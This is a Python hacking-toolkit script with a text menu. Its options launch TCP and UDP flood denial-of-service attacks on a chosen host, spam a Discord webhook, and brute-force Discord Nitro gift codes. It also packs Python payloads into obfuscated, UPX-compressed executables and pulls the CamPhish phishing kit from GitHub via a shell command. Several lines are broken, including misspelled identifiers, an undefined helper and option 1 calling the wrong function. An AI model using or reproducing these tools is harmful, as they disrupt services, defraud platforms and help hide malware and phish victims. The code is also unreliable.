import whois
import requests
import socket
import sys
import json
import time
import base64
import hashlib
import requests
import zipfile
import os
import asyncio
from bs4 import BeautifulSoup

async def def_dos():
    import asyncio, socket, random, string
    host = input("IP o dominio: ").strip()
    port = int(input("Puerto (default 80): ") or 80)
    threads = int(input("Hilos (default 500): ") or 500)
    async def hit():
        while True:
            try:
                s = socket.socket(socket.AF_INET,ocket.SOCK_STREAM)
                s.setblocking(False)
                await asyncio.get_event_loop().sock_connect(s, (host, port))
                req = f"GET /?{''.join(random.choices(string.ascii_letters, k=8))} HTTP/1.1\r\nHost: {host}\r\n\r\n"
                await asyncio.get_event_loop().sock_sendall(s, req.encode())
                s.close()
            except: pass
    await asyncio.gather(*[hit() for _ in range(threads)])

async def def_ddos():
    import asyncio, socket, random, string, os, threading, time
    
    target = input("IP ou domínio: ").strip()
    port   = int(input("Porta (padrão 80): ") or 80)
    thr    = int(input("Threads por worker (padrão 400): ") or 400)
    
    def flood():
        while True:
            try:
                s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
                data = os.urandom(1024)
                addr = (target, port)
                while True:
                    s.sendto(data, addr)
            except:
                pass
    
    async def launcher():
        workers = max(1, os.cpu_count())
        for _ in range(workers):
            threading.Thread(target=flood, daemon=True).start()
        while True:
            await asyncio.sleep(1)
    
    await launcher()

async def def_weebhookspam():
    import aiohttp, asyncio, json
    
    url = input("Webhook URL URL: ").strip()
    msg = input("Mensaje a spammear: ").strip()
    cant = int(input("Cantidad de mensajes: ").strip())
    
    async def send():
        async with aiohttp.ClientSession() as s:
            payload = json.dumps({"content": msg})
            headers = {"Content-Type": "application/json"}
            for _ in range(cant):
                async with s.post(url, data=payload, headers=headers) as r:
                    pass
    
    await send()


async def def_obfuscator():
    import os, subprocess, sys, shutil, tempfile, zipfile
    from pathlib import Path
    
    py_file = input("Ruta del .py a obfuscar: ").strip()
    out_exe = input("Nombre del .exe resultante (sin extensión): ").strip()
    
    work_dir = tempfile.mkdtemp(prefix="obs_")
    

    cython_script = f"""
import py_compile, compileall, marshal, types, base64, zlib, os, sys
from distutils.core import setup
from Cython.Build import cythonize
import shutil, subprocess

# Obfuscar código fuente con marshal + zlib
with open(r"{py_file}", "rb") as f:
    code = compile(f.read(), "hidden", "exec")
marshalled = marshal.dumps(code)
compressed = zlib.compress(marshalled)
encoded = base64.b85encode(compressed)

# Crear loader .pyx
loader = '''
import marshal, zlib, base64, sys, os
code = marshal.loads(zlib.decompress(base64.b85decode({encoded})))
exec(code, {{"__builtins__": __builtins__}})
'''
with open("{work_dir}/loader.pyx", "w") as f:
    f.write(loader)

# Compilar con Cython
setup(
    ext_modules = cythonize("{work_dir}/loader.pyx", compiler_directives={{"language_level": 3, "always_allow_keywords": True}}),
    script_args=["build_ext", "--inplace"]
)
"""
    
    with open(f"{work_dir}/build.py", "w") as f:
        f.write(cython_script)
    
    subprocess.run([sys.executable, f"{work_dir}/build.py"], cwd=work_dir, capture_output=True)
    
    nim_wrapper = f"""
import os, sys, importlib.util, ctypes
from pathlib import Path

# Cargar módulo compilado
lib_path = str(Path(__filefile__).parent / "loader.so")
if os.name == "nt":
    lib_path = str(Path(__file__).parent / "loader.pyd")
    
spec = importlib.util.spec_from_file_location("loader", lib_path)
loader = importlib.util.module_from_spec(spec)
spec.loader.exec_module(loader)
"""
    
    with open(f"{work_dir}/nim_wrapper.py", "w") as f:
        f.write(nim_wrapper)
    
    nim_code = f"""
import os, osproc, strutils

const wrapperPath = "{work_dir}/nim_wrapper.py"

proc main() =
  when defined(windows):
    let cmd = "pythonw " & wrapperPath
  else:
    let cmd = "python3 " & wrapperPath
  
  discard execShellCmd(cmd)

when isMainModule:
  main()
"""
    
    with open(f"{work_dir}/main.nim", "w") as f:
        f.write(nim_code)
    
    nim_cmd = ["nim", "c", "-d:release", "--opt:size", "--passC:-flto", "--passL:-flto", 
               f"{work_dir}/main.nim", "-o", f"{out_exe}.exe"]
    subprocess.run(nim_cmd)
    
    subprocess.run(["upx", "--best", "--lzma", f"{out_exe}.exe"], capture_output=True)
    
    shutil.rmtree(work_dir, ignore_errors=True)
    
    print(f"[+] {out_exe}.exe generado en {Path.cwd()}")


async def def_nitrogenerator():
    import aiohttp, asyncio, string, random, json

    url_check = "https://discordapp.com/api/v9/entitlements/gift-codes/"
    cant      = int(input("Códigos a probar: ").strip())
    workers   = int(input("Workers simultáneos: ").strip())

    async def worker(q):
        async with aiohttp.ClientSession() as s:
            while True:
                code = "".join(random.choices(string.ascii_uppercase + string.digits + string.ascii_lowercase, k=16))
                try:
                    async with s.get(f"{url_check}{code}", timeout=4) as r:
                        if r.status == 200:
                            print(f"[VÁLIDO] https://discord.gift/{code}")
                            with open("hits.txt", "a") as f:
                                f.write(f"https://discord.gift/{code}\n")
                except:
                    pass
                q.task_done()

    q = asyncio.Queue()
    for _ in range(cant):
        q.put_nowait(None)

    tasks = [asyncio.create_task(worker(q)) for _ in range(workers)]
    await q.join()
    for t in tasks:
        t.cancel()

def subdomain():
    if requests is None or BeautifulSoup is None:
        print(colored_gradient("Missing libraries (requests/bs4)", 0, 1))
        return

    target = input("Enter Target: ")
    if not target:
        print(colored_gradient("No target provided", 0, 1))
        return

    if not target.startswith("http"):
        target = "http://" + target

    try:
        resp = requests.get(target, timeout=8)
        soup = BeautifulSoup(resp.text, "html.parser")
        links = soup.find_all("a")

        for link in links:
            href = link.get("href")
            if href:
                print(colored_gradient(href, 0, 1))
                time.sleep(0.03)

    except Exception as e:
        print(colored_gradient(f"Error: {e}", 0, 1))

def install_campish():
    os.system("git clone https://github.com/techchipnet/CamPhish && cd CamPish && bash campish.sh")

def install_dorker():
    os.system("pip install git+https://github.com/RevoltSecurities/GoogleDorker --break-system-packages")



def url_shortener():
    url = input("URL a acortar: ")
    api = "https://tinyurl.com/api-create.php?url="
    try:
        short = requests.get(api + url).text
        print("URL acortada:", short)
    except:
        print("Error al acortar la URL.")

def base64_tool():
    print("[1] Encode")
    print("[2] Decode")
    op = input("Elige: ")
    if op == "1":
        txt = input("Texto a encode: ").encode()
        print(base64.b64encode(txt).decode())
    elif op == "2":
        txt = input("Texto en base64 a decode: ").encode()
        try:
            print(base64.b64decode(txt).decode())
        except:
            print("Base64 inválido.")
    else:
        print("Opción inválida.")


def hash_generator():
    txt = input("Texto a hashear: ").encode()
    md5 = hashlib.md5(txt).hexdigest()
    sha1 = hashlib.sha1(txt).hexdigest()
    sha256 = hashlib.sha256(txt).hexdigest()
    print("\nMD5    :", md5)
    print("SHA1   :", sha1)
    print("SHA256 :", sha256)

def main():
    banner = """
    :'#######::::::::'########::::::'#####::::::'########::'#######:::'#######::'##:::::::
'##.... ##::::::: ##.....::::::'##.. ##:::::... ##..::'##.... ##:'##.... ##: ##:::::::
..::::: ##::::::: ##::::::::::'##:::: ##::::::: ##:::: ##:::: ##: ##:::: ##: ##:::::::
:'#######:::::::: #######::::: ##:::: ##::::::: ##:::: ##:::: ##: ##:::: ##: ##:::::::
'##::::::::::::::...... ##:::: ##:::: ##::::::: ##:::: ##:::: ##: ##:::: ##: ##:::::::
 ##::::::::::::::'##::: ##::::. ##:: ##:::::::: ##:::: ##:::: ##: ##:::: ##: ##:::::::
 #########:::::::. ######::::::. #####::::::::: ##::::. #######::. #######:: ########:
.........:::::::::......::::::::.....::::::::::..::::::.......::::.......:::........::

"""
    print(banner)
    print("""
    [1] DoS Flood
    [2] Webhook Spammer
    [3] Obfuscator
    [4] Nitro Generator
    [5] DDos
    [6] Subdomain Finder 
    [7] Exit

----------------------------------------------------- 
               Install Tools CMD
    [8] Install CamPhish
    [9] Install Dorker
    
----------------------------------------------------- 
             Developer & Utily Tools

    [10] URL Shortener
    [11] Base64 Encoder/Decoder
    [12] Hash Generator
 

    """)

    option = int(input("Select an option: "))
    return option


option = main()

if option == 1:
    asyncio.run(def_ddos())

elif option == 2:
    asyncio.run(def_weebhookspam())

elif option == 3:
    asyncio.run(def_obfuscator())

elif option == 4:
    asyncio.run(def_nitrogenerator())

elif option == 5:
    asyncio.run(def_ddos())

elif option == 6:
    asyncio.run(subdomain())

elif option == 7:
    exit()

elif option == 8:
    install_campish()

elif option == 9:
    install_dorker()

elif option == 10:
    url_shortener()

elif option == 11:
    base64_tool()

elif option == 12:
    hash_generator()


if __name__ == "__main__":
    main()
